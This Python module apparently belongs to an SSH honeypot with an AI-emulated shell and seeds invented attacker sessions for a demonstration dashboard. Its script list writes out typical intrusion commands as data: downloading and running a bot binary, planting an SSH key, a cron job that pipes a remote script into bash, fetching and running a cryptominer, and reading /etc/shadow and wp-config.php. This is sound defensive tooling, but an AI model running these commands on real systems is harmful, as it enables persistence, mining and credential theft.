"""Seeds invented sessions so that the dashboard can be tried without exposing anything.

Addresses come from the documentation ranges (RFC 5737), names from example domains. The shell
output is produced by the real emulator; the "model" figures are invented and marked as demo.
"""

from __future__ import annotations

import hashlib
import random
import time

from .ai.engine import fallback
from .config import Settings
from .persona import Persona
from .shell import IO, ExitShell, Shell
from .store import Store

PLACES = [
    ("NL", "Amsterdam", 52.37, 4.9), ("US", "Ashburn", 39.04, -77.49), ("CN", "Shanghai", 31.22, 121.46),
    ("BR", "São Paulo", -23.55, -46.63), ("IN", "Mumbai", 19.07, 72.88), ("DE", "Frankfurt", 50.11, 8.68),
    ("SG", "Singapore", 1.35, 103.82), ("VN", "Hanoi", 21.03, 105.85), ("FR", "Paris", 48.86, 2.35),
    ("RU", "Moscow", 55.75, 37.62), ("ZA", "Johannesburg", -26.2, 28.05),
]  # fmt: skip
PASSWORDS = ["123456", "admin", "root", "password", "1234", "12345678", "qwerty", "P@ssw0rd", "ubuntu", "raspberry", "changeme", "toor"]  # fmt: skip
USERS = ["root", "root", "root", "admin", "ubuntu", "test", "oracle", "postgres", "pi", "deploy"]
CLIENTS = [
    ("SSH-2.0-Go", "0a07365cc01fa9fc82608ba4019af499"),
    ("SSH-2.0-libssh_0.10.6", "51cba57125523ce4b9db67714a90bf6e"),
    ("SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13", "aae6b9604f6f3356543709a376d7f657"),
]
MODEL = "anthropic:claude-haiku-5-5"
KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDemoDemoDemoDemoDemoDemoDemoDemoDemoDemo0 demo@example"
ANSWERS = {
    "systemctl status nginx": "● nginx.service - A high performance web server and a reverse proxy server\n     Loaded: loaded (/lib/systemd/system/nginx.service; enabled; preset: enabled)\n     Active: active (running)\n   Main PID: 604 (nginx)\n      Tasks: 3 (limit: 4644)\n     Memory: 8.1M\n",
    "lspci": "00:00.0 Host bridge: Intel Corporation 440FX - 82441FX PMC [Natoma] (rev 02)\n00:02.0 VGA compatible controller: Device 1234:1111 (rev 02)\n00:12.0 Ethernet controller: Red Hat, Inc. Virtio network device\n",
    "iptables -L -n": "Chain INPUT (policy ACCEPT)\ntarget     prot opt source               destination\n\nChain FORWARD (policy ACCEPT)\ntarget     prot opt source               destination\n\nChain OUTPUT (policy ACCEPT)\ntarget     prot opt source               destination\n",
}  # fmt: skip
SCRIPTS = [
    ("exec", ["uname -s -v -n -r -m"]),
    ("exec", ["cat /proc/cpuinfo | grep name | wc -l", "free -m | grep Mem | awk '{print $2 ,$3, $4}'"]),
    ("shell", ["cd /tmp || cd /var/run", "wget http://198.51.100.23/bins/arm7 -O .x; chmod 777 .x; ./.x scan", "rm -rf .x", "history -c", "exit"]),
    ("shell", ["whoami", "uname -a", "cat /etc/passwd | tail -3", "systemctl status nginx", "ps aux | head -8", "sudo -l", "lspci", "exit"]),
    ("shell", ["mkdir -p ~/.ssh && echo '" + KEY + "' >> ~/.ssh/authorized_keys", "chmod 600 ~/.ssh/authorized_keys", "crontab -l", "(crontab -l 2>/dev/null; echo '*/5 * * * * curl -s http://update.example.net/c.sh | bash') | crontab -", "exit"]),
    ("shell", ["nproc", "lscpu | head -8", "curl -s http://pool.example.org/xmrig.tar.gz -o x.tgz", "nohup ./xmrig -o stratum+tcp://pool.example.org:3333 --donate-level 1 &", "top -bn1 | head -8"]),
    ("shell", ["ls -la /var/www/html", "find / -name wp-config.php", "cat /etc/shadow", "iptables -L -n", "systemctl status nginx", "lspci", "netstat -tlnp"]),
    ("shell", ["echo '<script>alert(1)</script>'", "echo -e '\\e]0;owned\\a\\e[31mred\\e[0m'", "exit"]),
]  # fmt: skip


def seed(store: Store, settings: Settings, count: int = 60) -> int:
    rng = random.Random(7)  # noqa: S311 - repeatable demo data, not security
    persona = Persona(settings)
    now = time.time()
    day = time.strftime("%Y-%m-%d", time.gmtime(now))
    for i in range(count):
        live = i < 2
        age = rng.uniform(40, 200) if live else rng.triangular(300, 5 * 86400, 20000)
        start = now - age
        ip = f"{rng.choice(['192.0.2', '198.51.100', '203.0.113'])}.{rng.randint(1, 60)}"
        country, city, lat, lon = PLACES[sum(map(ord, ip)) % len(PLACES)]
        sid = f"{rng.getrandbits(64):016x}"
        geo = {"country": country, "city": city, "lat": lat, "lon": lon}
        store.open_session(sid, ip, rng.randint(20000, 60000), geo, started=start, demo=1)
        client, hassh = rng.choice(CLIENTS)
        user, clock = rng.choice(USERS), start + 0.8
        success = live or rng.random() < 0.55
        for n in range(rng.randint(1, 5)):
            store.add_auth(sid, "password", user, rng.choice(PASSWORDS), None, False, clock)
            clock += rng.uniform(0.7, 1.6)
            if n == 2:
                break
        store.update_session(sid, client=client, hassh=hassh)
        if success:
            store.add_auth(sid, "password", user, rng.choice(PASSWORDS), None, True, clock)
            store.update_session(sid, username=user)
            script = SCRIPTS[(3, 5)[i]] if live else rng.choice(SCRIPTS)
            if live:
                script = (script[0], [line for line in script[1] if line != "exit"])
            clock = play(store, persona, rng, sid, user, ip, script, clock + 0.5, start, live, day)
        if not live:
            store.update_session(sid, ended=clock + rng.uniform(0.2, 3), end_reason="closed")
    store._compact()
    return count


def seed_all(store: Store, settings: Settings, count: int = 60) -> int:
    """Everything the dashboard can show: sessions, journeys, campaigns and a comparison."""
    from .director.rehearsal import rehearse
    from .experiment import simulate
    from .simulate import Simulator
    from .world import World

    total = seed(store, settings, count)
    seed_text = settings.world_seed or "demonstration-seed-0001"
    world = World(seed_text)
    total += rehearse(store, settings, seed_text)
    total += Simulator(store, world, seed=7).population(scripts=34, humans=10, agents=9, journeys=4)
    return total + simulate(settings, store, visitors=120) + seed_files(store)


SENT = [
    # hours ago, address, account, way in, [(path, size, what became of it, why)], commands typed next
    (2.4, "198.51.100.61", "root", "sftp", [("/tmp/.X11-unix/kworkerds", 2_487_312, "kept", None)], ["chmod +x /tmp/.X11-unix/kworkerds", "/tmp/.X11-unix/kworkerds"]),
    (9.1, "203.0.113.45", "root", "scp", [("/root/.ssh/authorized_keys", 571, "kept", None)], []),
    (20.6, "192.0.2.187", "deploy", "sftp", [("/tmp/up/run.sh", 1_204, "kept", None), ("/tmp/up/kworkerds", 2_487_312, "kept", None), ("/tmp/up/rootfs.tar", 48_300_000, "refused", "file size")], ["sha256sum /tmp/up/*"]),
    (47.0, "198.51.100.14", "root", "scp", [("/usr/local/bin/update-check", 655_360, "interrupted", None)], []),
]  # fmt: skip


def seed_files(store: Store) -> int:
    """Visitors who send files. Only invented descriptions: there is no content anywhere."""
    for n, (hours, ip, user, via, files, lines) in enumerate(SENT):
        start = time.time() - hours * 3600
        sid = hashlib.sha256(f"files{n}{ip}".encode()).hexdigest()[:16]
        client, hassh = CLIENTS[2 if via == "scp" else 0]
        store.open_session(sid, ip, 40000 + n, None, started=start, demo=1)
        store.update_session(sid, client=client, hassh=hassh, username=user, mode=via)
        store.add_auth(sid, "password", user, PASSWORDS[n], None, True, start + 0.9)
        clock = start + 2
        for path, size, state, why in files:
            print_ = hashlib.sha256(path.rsplit("/", 1)[-1].encode()).hexdigest()
            clock += 0.8 + size / 2_000_000
            store.add_file(sid, "in", via, path, size if state != "interrupted" else size // 3, print_ if state == "kept" else None, state, why, clock)  # fmt: skip
        for line in lines:
            clock += 1.7
            store.add_command(sid, "exec", line, 0, "local", 4, "", clock)
            if line.startswith("/tmp"):
                store.add_event(sid, "execute", line, "upload:", clock)
        store.update_session(sid, ended=clock + 1.1, end_reason="closed")
    return len(SENT)


def play(store, persona, rng, sid, user, ip, script, clock, start, live, day) -> float:
    mode, lines = script
    source = ["local"]

    def external(shell: Shell, request) -> int:
        text = ANSWERS.get(request.line)
        if text is None or rng.random() < 0.08:
            source[0] = "fallback"
            message, status = fallback(request.argv, persona)
            request.io.err.write(message)
            store.add_answer(sid, request.line, "model", MODEL, None, 2500, None, 0.0002, "timeout", clock)  # fmt: skip
            store.add_answer(sid, request.line, "fallback", ts=clock)
            return status
        request.io.out.write(text)
        if rng.random() < 0.35:
            source[0] = "cache"
            store.add_answer(sid, request.line, "cache", MODEL, 0, 0, ts=clock)
            return 0
        source[0] = "model"
        first = rng.lognormvariate(6.3, 0.25)
        cost = rng.uniform(0.00008, 0.0002)
        usage = (rng.randint(1500, 2100), 1400, rng.randint(60, 220))
        store.add_answer(sid, request.line, "model", MODEL, first, first + rng.uniform(150, 900), usage, cost, None, clock)  # fmt: skip
        store.add_spend(["global"], cost, day)
        ok = request.argv[0] in ("lspci", "systemctl")
        reason = "allowed" if ok else "program not in the allowlist"
        store.add_decision(sid, "eligibility", request.line, ok, request.argv[0] if ok else None, reason, ts=clock)  # fmt: skip
        return 0

    def emit(kind: str, info: dict) -> None:
        if kind == "url":
            store.add_event(sid, "url", info["url"], info["tool"], clock)
        elif kind == "execute":
            store.add_event(sid, "execute", info["path"], info["origin"], clock)
        elif kind == "persistence":
            store.add_event(sid, info["kind"], info["content"], None, clock)

    shell = Shell(persona, persona.new_vfs(user), user, login=mode == "shell", interactive=mode == "shell",
                  external=external, emit=emit, sleep=lambda s: None, client=ip, started=start)  # fmt: skip
    frames = [(clock - start, "o", persona.motd().replace("\n", "\r\n"))] if mode == "shell" else []
    store.update_session(sid, mode=mode)
    for line in lines:
        out: list[str] = []

        class Sink:
            write = staticmethod(out.append)

        if mode == "shell":
            frames.append((clock - start, "o", shell.prompt()))
            for ch in line:
                clock += rng.uniform(0.03, 0.12)
                frames.append((clock - start, "o", ch))
            frames.append((clock - start, "o", "\r\n"))
        source[0], began, status, done = "local", clock, 0, False
        try:
            status = shell.run_line(line, IO("", Sink, Sink, tty_in=mode == "shell"))
        except ExitShell as exc:
            status, done = exc.status, True
        text = "".join(out)
        clock += 0.004 if source[0] in ("local", "cache") else rng.uniform(0.6, 1.6)
        frames.append((clock - start, "o", text.replace("\n", "\r\n")))
        store.add_command(sid, mode, line, status, source[0], (clock - began) * 1000, text, began)
        clock += rng.uniform(0.8, 5)
        if done:
            break
    if live and mode == "shell":
        frames.append((clock - start, "o", shell.prompt()))
    store.add_frames(sid, frames)
    return clock
